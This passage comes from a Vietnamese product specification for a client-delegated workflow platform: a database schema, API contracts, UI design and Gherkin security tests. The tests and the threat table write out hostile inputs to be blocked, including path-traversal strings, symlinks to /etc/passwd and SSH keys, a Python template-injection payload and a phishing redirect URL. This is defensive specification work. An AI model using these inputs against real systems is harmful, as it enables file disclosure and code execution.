  - Bắt buộc cấm dunder/prototype segments: `__*`, `prototype`, `constructor`, `__proto__`.
  - Tự động từ chối `eval`, `exec`, `compile`, `format_map`.
- **Built-In Server Nodes** (chạy trực tiếp trên Ubuntu Server, không cần Client):
  1. **`server.graphify.build_source`** *(Hợp nhất Trụ cột A vào Trụ cột B!)*: gọi thẳng `build_runner.run_graph_build_job_internal(...)` với cùng `workspace_guard`, concurrency limit và RBAC của người trigger (`project_id` khớp!).
  2. **`server.kb.hybrid_query`**: truy vấn Hybrid Graphify + HSG memory nội bộ của đúng `project_id`.
  3. **`server.ai.summarize`**: gọi LLM Gateway nội bộ (Mac Mini local LLM) qua `invoke_internal_chat` với nonce boundary chống prompt injection (`INV-WF-11`).
  4. **`server.doc.ingest`**: đẩy output Markdown/JSON đã sanitize vào Document Hub (`ingest_document_versioned`).
  5. **`server.logic.if` / `server.logic.switch` / `server.logic.wait_approval` / `server.logic.merge`**: node điều phối DAG nội bộ.

#### 3.2.7 Database Schema — Migration `019_dynamic_workflows.sql`
Đặt tại `src/projectbrain/migrations/019_dynamic_workflows.sql` (Master DB, đăng ký vào [core/db.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/core/db.py#L31-L62) `_MASTER_ONLY_TABLES`, ANSI SQL tương thích SQLite 3 & PostgreSQL 16):

```sql
-- ============================================================================
-- Migration 019: Dynamic Client-Delegated Workflow Platform (Master DB)
-- Dual-compatible ANSI DDL for SQLite 3 and PostgreSQL 16
-- Registered in core/db.py _MASTER_ONLY_TABLES
-- ============================================================================

-- 1. Registered Client Runners (Windows-First, Outbound-Only)
CREATE TABLE IF NOT EXISTS workflow_clients (
    client_id TEXT PRIMARY KEY,
    display_name TEXT NOT NULL,
    hostname TEXT NOT NULL DEFAULT '',
    os_name TEXT NOT NULL DEFAULT 'windows',     -- 'windows' | 'linux' | 'macos'
    runner_version TEXT NOT NULL DEFAULT '',
    token_hash TEXT NOT NULL,                   -- SHA-256 of pb_cli_* token (never plaintext)
    token_prefix TEXT NOT NULL DEFAULT '',      -- first 10 chars for display
    status TEXT NOT NULL DEFAULT 'pending_approval', -- 'pending_approval' | 'approved' | 'disabled' | 'revoked'
    connection_state TEXT NOT NULL DEFAULT 'offline', -- 'online' | 'offline' | 'paused'
    transport TEXT NOT NULL DEFAULT 'ws',       -- 'ws' | 'long_poll'
    allowed_projects_json TEXT NOT NULL DEFAULT '[]', -- explicit list of sub-project IDs
    allowed_url_prefixes_json TEXT NOT NULL DEFAULT '[]', -- e.g. ["https://ae.internal/"]
    owner_username TEXT,
    approved_by TEXT,
    approved_at BIGINT,
    revoked_by TEXT,
    revoked_at BIGINT,
    revoked_reason TEXT,
    last_ip TEXT,
    last_heartbeat_at BIGINT,
    created_at BIGINT NOT NULL,
    updated_at BIGINT NOT NULL
);
CREATE INDEX IF NOT EXISTS idx_wf_clients_status
    ON workflow_clients(status, connection_state);

-- 2. Dynamic Client Capabilities (JSON Schema Driven)
CREATE TABLE IF NOT EXISTS workflow_client_capabilities (
    id TEXT PRIMARY KEY,                        -- "<client_id>::<capability_id>"
    client_id TEXT NOT NULL,
    capability_id TEXT NOT NULL,
    version TEXT NOT NULL DEFAULT '1.0.0',
    display_name TEXT NOT NULL,
    category TEXT NOT NULL DEFAULT 'custom',
    platform_tags_json TEXT NOT NULL DEFAULT '[]',
    risk_level TEXT NOT NULL DEFAULT 'medium',  -- 'low' | 'medium' | 'high'
    admin_risk_override TEXT,                   -- if set by Admin/PM, client cannot downgrade
    requires_approval_default INTEGER NOT NULL DEFAULT 0,
    max_duration_sec INTEGER NOT NULL DEFAULT 180,
    input_schema_json TEXT NOT NULL,
    output_schema_json TEXT NOT NULL DEFAULT '{}',
    enabled INTEGER NOT NULL DEFAULT 1,
    updated_at BIGINT NOT NULL,
    UNIQUE(client_id, capability_id)
);
CREATE INDEX IF NOT EXISTS idx_wf_cap_lookup
    ON workflow_client_capabilities(capability_id, enabled);

-- 3. Workflow Definitions (Scoped to Sub-Project)
CREATE TABLE IF NOT EXISTS workflow_definitions (
    workflow_id TEXT PRIMARY KEY,
    project_id TEXT NOT NULL,
    slug TEXT NOT NULL,
    name TEXT NOT NULL,
    description TEXT NOT NULL DEFAULT '',
    is_template INTEGER NOT NULL DEFAULT 0,
    cloned_from_workflow_id TEXT,
    latest_version INTEGER NOT NULL DEFAULT 1,
    active_version INTEGER,
    status TEXT NOT NULL DEFAULT 'draft',       -- 'draft' | 'active' | 'archived'
    created_by TEXT NOT NULL,
    updated_by TEXT NOT NULL,
    created_at BIGINT NOT NULL,
    updated_at BIGINT NOT NULL,
    UNIQUE(project_id, slug)
);
CREATE INDEX IF NOT EXISTS idx_wf_def_proj
    ON workflow_definitions(project_id, status, updated_at);

-- 4. Immutable Workflow Versions (DAG JSON)
CREATE TABLE IF NOT EXISTS workflow_versions (
    version_id TEXT PRIMARY KEY,
    workflow_id TEXT NOT NULL,
    project_id TEXT NOT NULL,
    version_num INTEGER NOT NULL,
    dag_json TEXT NOT NULL,                     -- validated nodes, edges, trigger schema
    input_schema_json TEXT NOT NULL DEFAULT '{}',
    dag_sha256 TEXT NOT NULL,
    change_note TEXT NOT NULL DEFAULT '',
    published_by TEXT NOT NULL,
    published_at BIGINT NOT NULL,
    UNIQUE(workflow_id, version_num)
);
CREATE INDEX IF NOT EXISTS idx_wf_ver_proj
    ON workflow_versions(project_id, workflow_id, version_num);

-- 5. Workflow Runs
CREATE TABLE IF NOT EXISTS workflow_runs (
    run_id TEXT PRIMARY KEY,
    workflow_id TEXT NOT NULL,
    version_id TEXT NOT NULL,
    version_num INTEGER NOT NULL,
    project_id TEXT NOT NULL,
    status TEXT NOT NULL DEFAULT 'queued',      -- 'queued' | 'running' | 'waiting_approval' | 'done' | 'failed' | 'cancelled' | 'killed'
    trigger_type TEXT NOT NULL DEFAULT 'manual', -- 'manual' | 'mcp' | 'schedule' | 'api'
    trigger_input_json TEXT NOT NULL DEFAULT '{}', -- DLP-masked
    output_summary_json TEXT,                   -- DLP-masked
    triggered_by TEXT NOT NULL,
    triggered_role TEXT NOT NULL,
    error_code TEXT,
    error_detail TEXT,
    kill_requested_at BIGINT,
    kill_requested_by TEXT,
    started_at BIGINT,
    finished_at BIGINT,
    created_at BIGINT NOT NULL,
    updated_at BIGINT NOT NULL
);
CREATE INDEX IF NOT EXISTS idx_wf_runs_proj_ts
    ON workflow_runs(project_id, created_at);
CREATE INDEX IF NOT EXISTS idx_wf_runs_status
    ON workflow_runs(status, created_at);

-- 6. Step Executions (Per DAG Node)
CREATE TABLE IF NOT EXISTS workflow_step_runs (
    step_run_id TEXT PRIMARY KEY,
    run_id TEXT NOT NULL,
    project_id TEXT NOT NULL,
    node_id TEXT NOT NULL,
    node_type TEXT NOT NULL,                    -- built-in or capability_id
    assigned_client_id TEXT,
    attempt INTEGER NOT NULL DEFAULT 1,
    status TEXT NOT NULL DEFAULT 'pending',     -- 'pending' | 'waiting_approval' | 'leased' | 'running' | 'done' | 'failed' | 'skipped' | 'cancelled' | 'killed'
    resolved_input_json TEXT,                   -- DLP-masked
    output_json TEXT,                           -- DLP-masked & prompt-injection sanitized
    logs_tail_json TEXT NOT NULL DEFAULT '[]',
    artifacts_json TEXT NOT NULL DEFAULT '[]',  -- artifact IDs & metadata
    error_code TEXT,
    error_detail TEXT,
    started_at BIGINT,
    finished_at BIGINT,
    updated_at BIGINT NOT NULL
);
CREATE INDEX IF NOT EXISTS idx_wf_steps_run
    ON workflow_step_runs(run_id, node_id, attempt);
CREATE INDEX IF NOT EXISTS idx_wf_steps_client
    ON workflow_step_runs(assigned_client_id, status);

-- 7. Single-Use HMAC-SHA256 Scoped Task Leases
CREATE TABLE IF NOT EXISTS workflow_task_leases (
    jti TEXT PRIMARY KEY,
    nonce TEXT NOT NULL,
    run_id TEXT NOT NULL,
    step_run_id TEXT NOT NULL,
    client_id TEXT NOT NULL,
    project_id TEXT NOT NULL,
    capability_id TEXT NOT NULL,
    risk_level TEXT NOT NULL,
    allowed_url_prefixes_json TEXT NOT NULL,
    max_duration_sec INTEGER NOT NULL,
    status TEXT NOT NULL DEFAULT 'issued',      -- 'issued' | 'consumed' | 'completed' | 'expired' | 'revoked'
    issued_at BIGINT NOT NULL,
    exp_at BIGINT NOT NULL,
    consumed_at BIGINT,
    completed_at BIGINT,
    revoked_at BIGINT
);
CREATE INDEX IF NOT EXISTS idx_wf_leases_client_status
    ON workflow_task_leases(client_id, status, exp_at);
CREATE INDEX IF NOT EXISTS idx_wf_leases_run
    ON workflow_task_leases(run_id, status);

-- 8. Human-in-the-Loop Approval Gates
CREATE TABLE IF NOT EXISTS workflow_approvals (
    approval_id TEXT PRIMARY KEY,
    run_id TEXT NOT NULL,
    step_run_id TEXT NOT NULL,
    project_id TEXT NOT NULL,
    capability_id TEXT NOT NULL,
    risk_level TEXT NOT NULL DEFAULT 'high',
    requested_by TEXT NOT NULL,
    request_summary_json TEXT NOT NULL,         -- DLP-masked preview of target URL & actions
    status TEXT NOT NULL DEFAULT 'pending',     -- 'pending' | 'approved' | 'rejected' | 'expired'
    decided_by TEXT,
    decision_note TEXT,
    decided_at BIGINT,
    expires_at BIGINT NOT NULL,
    created_at BIGINT NOT NULL
);
CREATE INDEX IF NOT EXISTS idx_wf_approvals_proj_status
    ON workflow_approvals(project_id, status, created_at);

-- 9. Append-Only Immutable Audit Log (INV-WF-11)
CREATE TABLE IF NOT EXISTS workflow_audit_logs (
    audit_id TEXT PRIMARY KEY,
    project_id TEXT,                            -- nullable only for global client registration
    event_type TEXT NOT NULL,
    outcome TEXT NOT NULL,                      -- 'ok' | 'denied' | 'blocked' | 'failed'
    actor_username TEXT,
    actor_role TEXT,
    client_id TEXT,
    workflow_id TEXT,
    run_id TEXT,
    step_run_id TEXT,
    lease_jti TEXT,
    payload_sha256 TEXT,
    details_json TEXT NOT NULL DEFAULT '{}',    -- DLP-masked metadata only
    ip_address TEXT,
    created_at BIGINT NOT NULL
);
CREATE INDEX IF NOT EXISTS idx_wf_audit_proj_ts
    ON workflow_audit_logs(project_id, created_at);
CREATE INDEX IF NOT EXISTS idx_wf_audit_type_ts
    ON workflow_audit_logs(event_type, created_at);
```

#### 3.2.8 Phase 2 REST & WS API Contracts
- **Client Enrollment & Governance**:
  - `POST /workflows/clients/enrollment-tokens` (`admin`, `pm` — tạo mã 1 lần TTL 15 phút để máy Windows enroll an toàn)
  - `POST /workflows/clients/register` (dùng enrollment token + IP CIDR allowlist → trả `client_id` + `pb_cli_...` 1 lần, `status='pending_approval'`)
  - `GET /workflows/clients` (`admin`, `pm`, `tech_lead`, `ba`, `qc`, `auditor` — lọc theo `project_id`)
  - `POST /workflows/clients/{client_id}/approve` (`admin`, `pm` — gắn `allowed_projects`, `allowed_url_prefixes`)
  - `POST /workflows/clients/{client_id}/revoke` (`admin`, `pm` — Kill Switch `< 2s`)
  - `WS /ws/clients/connect` (outbound WS từ `pb_runner`)
  - `POST /workflows/clients/poll`, `/workflows/clients/tasks/{task_id}/ack|log|artifact|complete` (Long-Poll fallback + callback dùng Scoped Lease)
- **Definitions & Runs**:
  - `GET /workflows/capabilities` (trả danh sách hợp nhất Built-in Server nodes + Live approved Client capabilities trong `project_id`)
  - `POST /workflows`, `GET /workflows`, `GET /workflows/{workflow_id}`, `PUT /workflows/{workflow_id}/draft`, `POST /workflows/{workflow_id}/publish`, `POST /workflows/{workflow_id}/clone`
  - `POST /workflows/{workflow_id}/runs` (`202 Accepted { run_id, stream_url }`)
  - `GET /workflows/runs`, `GET /workflows/runs/{run_id}`, `GET /workflows/runs/{run_id}/stream` (SSE live node states/logs), `POST /workflows/runs/{run_id}/kill` (`< 2s`)
  - `GET /workflows/artifacts/{artifact_id}` (chỉ role được phép trong `project_id`, `Content-Disposition: attachment`, `X-Content-Type-Options: nosniff`, `resolve_project_jailed_path`).
- **Nginx Updates ([deploy/ges/nginx-ges.conf](file:///home/andrew/Documents/local-device/Project-Brain/deploy/ges/nginx-ges.conf))**:
  - `location /graphify/` → SSE-ready (`proxy_buffering off`, `proxy_read_timeout 3600s`).
  - `location /workflows/` → SSE-ready (`proxy_buffering off`, `proxy_read_timeout 3600s`).
  - `location = /ws/clients/connect` → WebSocket upgrade (`proxy_set_header Upgrade $http_upgrade; proxy_set_header Connection "upgrade"; proxy_read_timeout 3600s;`).
  - Tất cả 3 block lặp lại đầy đủ header stripping (`X-User-Id`, `X-PB-Role`, ...).

---

### 3.3 Phase 3: Visual Drag-and-Drop Workflow Studio (`/app/workflows`)

- **Routing & Navigation**:
  - Thêm route `/app/workflows` vào [app.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/app.js#L728-L770) và link `#btnTabWorkflows` vào [persona_nav.js](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/static/modules/persona_nav.js#L101-L195) cho `admin`, `pm`, `tech_lead`, `ba`, `qc` (core nav hoặc secondary tùy vai trò); ẩn hoàn toàn với `client`.
  - Module frontend mới: `src/projectbrain/server/static/modules/workflow_studio.js` (+ `workflow_canvas.js`, `workflow_inspector.js`).
- **100% Air-Gap Offline DAG Canvas (`INV-WF-12`)**:
  - Không tải bất kỳ thư viện CDN nào. Xây dựng DAG canvas nhẹ dựa trên **HTML5 SVG edges (bezier arrows) + draggable DOM nodes** (ES modules thuần + Pointer Events + pan/zoom CSS transform + undo/redo stack), đảm bảo tốc độ mượt với `<= 100` nodes và zero external supply-chain dependency.
- **Dynamic Node Palette**:
  - Tải live từ `GET /workflows/capabilities?project_id=<id>`.
  - Nhóm tự động: *Built-in Server* (`Build Graph`, `KB Query`, `AI Summarize`, `Doc Ingest`), *Logic* (`If`, `Switch`, `Merge`, `Wait Approval`), và *Client Capabilities* (tự sinh từ máy Windows đang online/approved kèm badge trạng thái `Online` / `Paused` / `Offline` và badge `risk_level`: `Low`/`Medium`/`High`).
- **Schema-Driven Inspector Form**:
  - Tự sinh input controls từ `capability.input_schema` (string, enum select, boolean toggle, number min/max, URL prefix hint, nested array actions builder cho `web_ae.open_and_execute`).
  - Hỗ trợ chèn biến an toàn (`{{trigger.input.*}}`, `{{steps.<upstream>.output.*}}`) từ autocomplete dropdown liệt kê đúng các node đứng trước trong DAG.
  - Mọi label/description render qua `textContent` / `DOMPurify.sanitize()`.
- **Per-Project Templates & Versioning (`v1`, `v2`, ...)**:
  - Đánh dấu một workflow là template trong `project_id`, clone thành bản nháp mới, diff tóm tắt JSON giữa các phiên bản (`v1` vs `v2`), rollback bằng cách publish phiên bản mới từ bản cũ (không ghi đè version lịch sử).
- **Live Run Monitor**:
  - Kết nối SSE `/workflows/runs/{run_id}/stream` (qua `fetch()` + `ReadableStream` + Bearer auth).
  - Tô màu viền node trực tiếp: `pending` (xám), `waiting_approval` (vàng hổ phách), `leased/running` (xanh dương pulse), `done` (xanh lá), `failed/killed` (đỏ), `skipped` (xám nhạt).
  - Click node mở side-panel xem: input đã mask, live logs, output JSON đã sanitize, ảnh screenshot thumbnail (`<img src="blob:...">` fetch kèm Bearer header để không lộ token).

---

### 3.4 Phase 4: ODC Enterprise Governance, CodeVista Adapter & M8 v2 Self-Learning Loop

1. **Approval Inbox** (`/app/workflows?view=approvals` + bell notification hook):
   - Danh sách hợp nhất mọi `workflow_approvals` đang `pending` (thuộc `project_id` của `admin`/`pm`), xem chi tiết `target_url`, `actions`, `risk_level`, người yêu cầu, nút **Approve** / **Reject** (bắt buộc nhập ghi chú khi Reject).
   - Endpoints: `GET /workflows/approvals`, `POST /workflows/approvals/{approval_id}/decide`.
2. **Optional `project_session_config` Vault Hook**:
   - Bật flag `PB_WF_ENABLE_SESSION_VAULT=true` để lưu tham chiếu session/credential cấu hình theo dự án, **bắt buộc mã hóa bằng `encrypt_secret()` (`pbenc:v1:`)** tại [security_guards.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/security_guards.py#L663-L674). Giải mã chỉ trong RAM ngay lúc tạo session cục bộ trên client (không ghi ra disk, không trả qua REST API list/get).
3. **CodeVista Client Adapter**:
   - Chuẩn hóa capability `codevista.ide_task` / `codevista.open_and_query` sử dụng cùng protocol WS/Long-Poll + Scoped Lease, cho phép Workflow gửi yêu cầu phân tích/mở context về IDE của dev (yêu cầu dev xác nhận cục bộ trên máy).
4. **MCP Tools Wiring ([role_catalog.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/role_catalog.py))**:
   - Thêm 2 MCP tool vào `MCP_TOOL_CATALOG`:
     - **`projectbrain_trigger_workflow`** (`access: "write"`, `admin_only: false`): kích hoạt workflow đã `active` trong đúng `project_id` của token OAuth/PAT. Trả `run_id` + status (nếu có step `high` risk sẽ tự dừng ở `waiting_approval`!).
     - **`projectbrain_get_workflow_run`** (`access: "read"`, `admin_only: false`): kiểm tra tiến độ, trạng thái step, output đã DLP-mask.
   - Gán mặc định: `admin`, `pm`, `tech_lead`, `ba`, `qc` (cả 2); `developer`/`dev_fe`/`dev_be` (chỉ `get_workflow_run`); `trainee`, `auditor` (`__none__`), `client` (không cấp).
5. **M8 v2 Self-Learning Loop (Tự động học lỗi lặp lại)**:
   - Khi cùng một `(workflow_id, node_id, error_code)` thất bại **`>= 3` lần trong 24 giờ** (bỏ qua `cancelled`/`killed` chủ động), DAG Engine tự động gọi [ingest_mistake_report(...)](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/graphify_engine/mistake_consolidator.py#L807) với `source_surface="workflow_engine"` (hoặc `mcp_tool` / mở rộng `VALID_SIGNAL_SOURCES` thêm `"workflow_engine"` và `ALLOWED_REPORT_KINDS` tương ứng) + `claim_type="verified_fact"`, `visibility="internal"`, nội dung đã DLP-mask & echo-stripped.
   - M8 v2 tự gom vào `mistake_observations` → đồng bộ lên **Living Project Pitfalls Page** để BA/QC/PM thấy ngay cảnh báo (vd: *selector nút Submit trên Web AE đã đổi*).

---

## 4. User Stories & Gherkin Acceptance Criteria

### 4.1 Phase 1 — UI Server Source Picker, Live Build SSE & Progressive Graph

#### US-1.1: Duyệt thư mục Server & Dry-Run Preview thành công
```gherkin
Feature: Safe Server Directory Browser & Dry-Run Preview (Phase 1)
  Background:
    Given PB_SERVER_MODE is "dedicated_project"
    And PB_PROJECT_WORKSPACE_ROOT is "/srv/odc/hospital-suite"
    And user "pm_emr" has role_preset "pm", capability "graph:build", and allowed_projects "core-emr"

  Scenario: PM duyệt thư mục và xem trước phân loại Code/Docs
    When "pm_emr" calls GET "/graphify/workspace-browse?project_id=core-emr&root_id=primary&path="
    Then response status is 200
    And response includes directory "core-emr-api" with is_git_repo true, git_branch "develop-ges", detected_languages containing "python"
    And response hides ".env", "id_rsa", "node_modules", "bin", "obj", and ".git"
    When "pm_emr" calls POST "/graphify/workspace-preview" with { project_id: "core-emr", root_id: "primary", rel_path: "core-emr-api", auto_split_docs: true }
    Then response status is 200
    And code_files_count reflects AST code files only
    And doc_files_count reflects Document Hub extensions (.md, .pdf, .docx, ...)
    And skipped_sensitive count is >= 0 without disclosing secret filenames
```

#### US-1.2: Async Build + Live SSE Streaming + Progressive `vis.Network` Rendering
```gherkin
  Scenario: Tech Lead build repo và xem đồ thị tăng trưởng trực tiếp qua SSE
    Given user "tl_emr" has role_preset "tech_lead" and allowed_projects "core-emr"
    When "tl_emr" submits POST "/graphify/build-jobs" with { project_id: "core-emr", source_id: "emr-api", root_id: "primary", rel_path: "core-emr-api", branch: "develop-ges", mode: "full", auto_split_docs: true, auto_link_sources: true }
    Then response status is 202 with a valid job_id and stream_url
    And opening GET "/graphify/build-jobs/{job_id}/stream" with Authorization header and Accept "text/event-stream"
    Then stream emits header "X-Accel-Buffering: no" and "Cache-Control: no-cache"
    And stream emits ordered events with monotonic "id" containing "phase", "progress", "log", at least one "graph_preview", and final "done"
    And every "graph_preview" snapshot contains <= 350 nodes and <= 500 edges
    And UI "#codegraphNetwork" updates incrementally during build and switches to full "/graphify/graph" after "done"
    And docs_ingested_count is persisted in Document Hub for "core-emr"
```

#### US-1.3: Chặn RBAC chặt chẽ cho 10 ODC roles + `client`
```gherkin
  Scenario Outline: Vai trò không có quyền build bị từ chối 403 trên mọi endpoint ghi/browse
    Given authenticated user has role_preset "<role>" and allowed_projects "core-emr"
    When user calls GET "/graphify/workspace-browse?project_id=core-emr&root_id=primary&path="
    Then response status is 403
    When user calls POST "/graphify/workspace-preview" for "core-emr"
    Then response status is 403
    When user calls POST "/graphify/build-jobs" for "core-emr"
    Then response status is 403
    When user calls POST "/graphify/build-jobs/{active_job_id}/cancel"
    Then response status is 403

    Examples:
      | role      |
      | developer |
      | dev_fe    |
      | dev_be    |
      | ba        |
      | qc        |
      | trainee   |
      | auditor   |
      | client    |

  Scenario: Developer/BA/QC vẫn xem được Graph & trạng thái build trong Sub-Project được phép
    Given authenticated user has role_preset "developer" and allowed_projects "core-emr"
    When user calls GET "/graphify/build-jobs?project_id=core-emr"
    Then response status is 200
    When user calls GET "/graphify/build-jobs?project_id=zalo-miniapp"
    Then response status is 403
```

#### US-1.4: Fail-Closed Workspace Root, Path Traversal & Symlink Escape
```gherkin
  Scenario: Server chưa cấu hình PB_PROJECT_WORKSPACE_ROOT phải fail-closed
    Given PB_PROJECT_WORKSPACE_ROOT is empty
    When "admin" calls GET "/graphify/workspace-roots?project_id=core-emr"
    Then response status is 503 with error_code "workspace_root_unconfigured"

  Scenario: Chặn Path Traversal và Prefix Confusion
    Given PB_PROJECT_WORKSPACE_ROOT is "/srv/odc/hospital-suite"
    And sibling directory "/srv/odc/hospital-suite-secret" exists
    When "admin" calls GET "/graphify/workspace-browse?project_id=core-emr&root_id=primary&path=../../etc"
    Then response status is 400
    When "admin" calls GET "/graphify/workspace-browse?project_id=core-emr&root_id=primary&path=../hospital-suite-secret"
    Then response status is 400

  Scenario: Chặn Symlink Escape khi duyệt và bỏ qua symlink file khi build
    Given "/srv/odc/hospital-suite/core-emr-api/escape_link" is a symlink pointing to "/etc/passwd"
    When "admin" calls POST "/graphify/workspace-preview" for "core-emr-api"
    Then skipped_symlinks is >= 1 and "/etc/passwd" contents are never read
    When "admin" calls GET "/graphify/workspace-browse?project_id=core-emr&root_id=primary&path=core-emr-api/escape_link"
    Then response status is 400 with error_code "symlink_escape_blocked"
```

#### US-1.5: Duplicate Lock, Concurrency Limit & Safe Cancel
```gherkin
  Scenario: Chặn build trùng lặp cùng (project_id, source_id, branch)
    Given a job is currently "running" for ("core-emr", "emr-api", "develop-ges")
    When "pm_emr" submits POST "/graphify/build-jobs" for ("core-emr", "emr-api", "develop-ges")
    Then response status is 409 Conflict with active_job_id pointing to the running job

  Scenario: Hủy job an toàn không ghi partial state
    Given a job is in phase "extracting_ast" at 40%
    When "tech_lead" calls POST "/graphify/build-jobs/{job_id}/cancel"
    Then response status is 200
    And runner stops before the next batch and skips "persisting"
    And SSE emits event "cancelled"
    And existing committed GraphStore data for that source remains intact
```

---

### 4.2 Phase 2 — Client Registry, Scoped Task Lease, DAG Engine & Windows `pb_runner`

#### US-2.1: Enrollment & Approval của Windows `pb_runner`
```gherkin
Feature: Dynamic Windows Client Onboarding & Security Lease (Phase 2)
  Scenario: Windows runner mới đăng ký không nhận task cho tới khi Admin/PM duyệt
    Given "pm_emr" creates a one-time enrollment token for project "core-emr"
    When Windows runner "cli_win_qa01" calls POST "/workflows/clients/register" with its token and capability "web_ae.open_and_execute"
    Then response status is 201 and client status is "pending_approval"
    And workflow engine never dispatches tasks to "cli_win_qa01"
    When "pm_emr" calls POST "/workflows/clients/cli_win_qa01/approve" with allowed_projects ["core-emr"] and allowed_url_prefixes ["https://ae-dev.hospital.local/"]
    Then client status becomes "approved" and is visible in "GET /workflows/capabilities?project_id=core-emr"
```

#### US-2.2: Single-Use HMAC Lease Anti-Replay, URL Allowlist & Chrome Profile
```gherkin
  Scenario: Từ chối lease bị sửa đổi, hết hạn hoặc phát lại (replay)
    Given a valid Scoped Task Lease "L1" was issued to "cli_win_qa01" for step "s1"
    When "cli_win_qa01" calls "/workflows/clients/tasks/s1/ack" with "L1"
    Then response status is 200 and lease status becomes "consumed"
    When an attacker replays "L1" to "/workflows/clients/tasks/s1/ack"
    Then response status is 403 with error_code "lease_already_consumed"
    And an immutable audit entry is appended to workflow_audit_logs
    When a client sends a tampered payload or expired lease
    Then response status is 403 with error_code "lease_invalid" or "lease_expired"

  Scenario: Runner chặn điều hướng ra ngoài URL allowlist
    Given lease allows only ["https://ae-dev.hospital.local/"]
    When Web AE attempts a redirect or action to "https://evil.example.com/phish"
    Then pb_runner page.route() aborts the request immediately
    And step fails with error_code "url_blocked_by_lease"

  Scenario: Kill Switch thu hồi Client / dừng tác vụ trong < 2s
    Given "cli_win_qa01" is executing step "s1" over WebSocket
    When "pm_emr" calls POST "/workflows/clients/cli_win_qa01/revoke"
    Then server updates DB status="revoked", revokes active leases, sends "control.kill", and closes WS
    And "cli_win_qa01" aborts the browser context within 2000ms
    And subsequent "/complete" callback from "cli_win_qa01" returns 403
```

#### US-2.3: Non-`eval` Expressions, High-Risk Approval Gate & Unified Graph Node
```gherkin
  Scenario: Chặn SSTI / code injection trong expression workflow
    Given a workflow draft contains "{{__class__.__mro__[1].__subclasses__()}}"
    When user calls POST "/workflows/{id}/publish"
    Then response status is 400 with error_code "unsafe_expression"

  Scenario: High-risk step tạm dừng chờ Admin/PM phê duyệt
    Given workflow has a step with risk_level "high"
    When "ba_emr" triggers POST "/workflows/{id}/runs"
    Then step transitions to "waiting_approval" and no lease is issued
    When "ba_emr" attempts POST "/workflows/approvals/{approval_id}/decide"
    Then response status is 403
    When "pm_emr" approves the gate
    Then engine issues a single-use Scoped Task Lease and dispatches to the approved Windows client

  Scenario: Workflow tích hợp Built-in Node server.graphify.build_source
    Given a workflow starts with "server.graphify.build_source" followed by "server.kb.hybrid_query"
    When "tech_lead" runs the workflow for "core-emr"
    Then step 1 creates a tracked graph_build_jobs record and completes with nodes_count/edges_count
    And step 2 resolves "{{steps.build_node.output.source_id}}" cleanly
```

---

### 4.3 Phase 3 — Visual Drag-and-Drop Workflow Studio (`/app/workflows`)

```gherkin
Feature: Air-Gapped Visual Workflow Studio (Phase 3)
  Scenario: BA kéo-thả workflow động không tải bất kỳ tài nguyên CDN nào
    Given user "ba_emr" has role_preset "ba" and allowed_projects "core-emr"
    And browser operates with zero external internet access (all non-LAN hosts blocked)
    When "ba_emr" opens "/app/workflows"
    Then page loads with zero network requests to external origins and zero CSP violations
    And Node Palette dynamically renders "web_ae.open_and_execute" from live registered Windows client schema
    And Inspector auto-generates form fields matching capability.input_schema
    When "ba_emr" saves, publishes v1, triggers run, and watches Live Run Monitor
    Then SSE updates node colors live from "pending" -> "running" -> "done"
    And clicking a finished node displays DLP-masked output JSON and screenshot artifact via authenticated Blob URL

  Scenario: Developer không có quyền thiết kế/chạy Workflow Studio
    Given user "dev_fe_emr" has role_preset "dev_fe" and allowed_projects "core-emr"
    When user submits POST "/workflows" or POST "/workflows/{id}/runs"
    Then response status is 403
```

---

### 4.4 Phase 4 — Approval Inbox, Session Vault, CodeVista Adapter & M8 v2 Loop

```gherkin
Feature: Enterprise Governance & Self-Learning Loop (Phase 4)
  Scenario: MCP tool kích hoạt workflow chịu cùng RBAC & High-Risk Gate
    Given "qc_emr" calls MCP "projectbrain_trigger_workflow" with workflow_id in "core-emr"
    Then a workflow run starts and returns run_id
    Given "auditor_1" attempts to call any workflow MCP tool
    Then call is denied (allowed_tools = "__none__")

  Scenario: Lỗi workflow lặp lại >= 3 lần/24h tự động báo M8 v2 Living Pitfalls
    Given step "open_ae_form" of workflow "wf_ae_smoke" fails 3 times in 24h with error_code "selector_timeout"
    Then engine invokes ingest_mistake_report with visibility "internal" and DLP-masked summary
    And M8 v2 records a mistake_episode linked to Living Project Pitfalls page for "core-emr"
```

---

## 5. Edge-Case & Adversarial Matrix

| Tình huống / Vector tấn công | Rủi ro | Biện pháp phòng thủ bắt buộc |
|---|---|---|
| **Symlink Attack** (symlink dir trỏ `/etc`, symlink file trỏ `/root/.ssh/id_rsa`, hoặc symlink chain vòng lặp) | Lộ file hệ thống, DoS loop | `os.walk(..., followlinks=False)`, `is_symlink()` trên mọi segment, `resolve().is_relative_to(allowed_root)`, trả `400` khi browse trực tiếp symlink, đếm `skipped_symlinks` khi preview/build. |
| **Giant 100k-Node / Monorepo Build** | Trình duyệt treo do vẽ 100k node `vis.Network`; tràn RAM SSE | Server-side degree ranking cắt snapshot `graph_preview` tối đa `PB_GRAPH_PREVIEW_MAX_NODES` (`300`) & `PB_GRAPH_PREVIEW_MAX_EDGES` (`500`). Frontend tắt physics khi `> 200` node, dùng `DataSet` diff update, cap 200 dòng console log DOM. Dry-run preview cap `max_scan_files=50000`. |
| **Concurrent Duplicate Build / Double Click** | Corrupt graph store, chiếm hết semaphore | Atomic lock `(project_id, source_id, branch)` ở Master DB (`pg_advisory_xact_lock` trên PG / `BEGIN IMMEDIATE` trên SQLite) trả `409 Conflict` kèm `active_job_id`. Frontend disable nút Build trong lúc pending. |
| **Client Disconnect Mid-Task (Wi-Fi/Sleep)** | Run bị treo `running` vĩnh viễn | Server phát hiện mất heartbeat sau 60s → đánh dấu client `offline`. Nếu lease chưa hết hạn + WS reconnect lại được → cho phép resume ack status; quá `exp_at` + grace 15s → chuyển step `failed (client_disconnected)`, nếu idempotent thì retry theo `retry_policy`, còn `high` risk KHÔNG tự chạy lại. |
| **Expired / Tampered / Replayed Lease** | Thực thi trái phép, privilege escalation | HMAC-SHA256 `compare_digest()`, `exp` ngắn, single-use atomic SQL `UPDATE ... WHERE status='issued' AND exp > ?`, khóa cứng `client_id` + `project_id` + `capability_id`. Mọi vi phạm ghi `workflow_audit_logs` mức cảnh báo. |
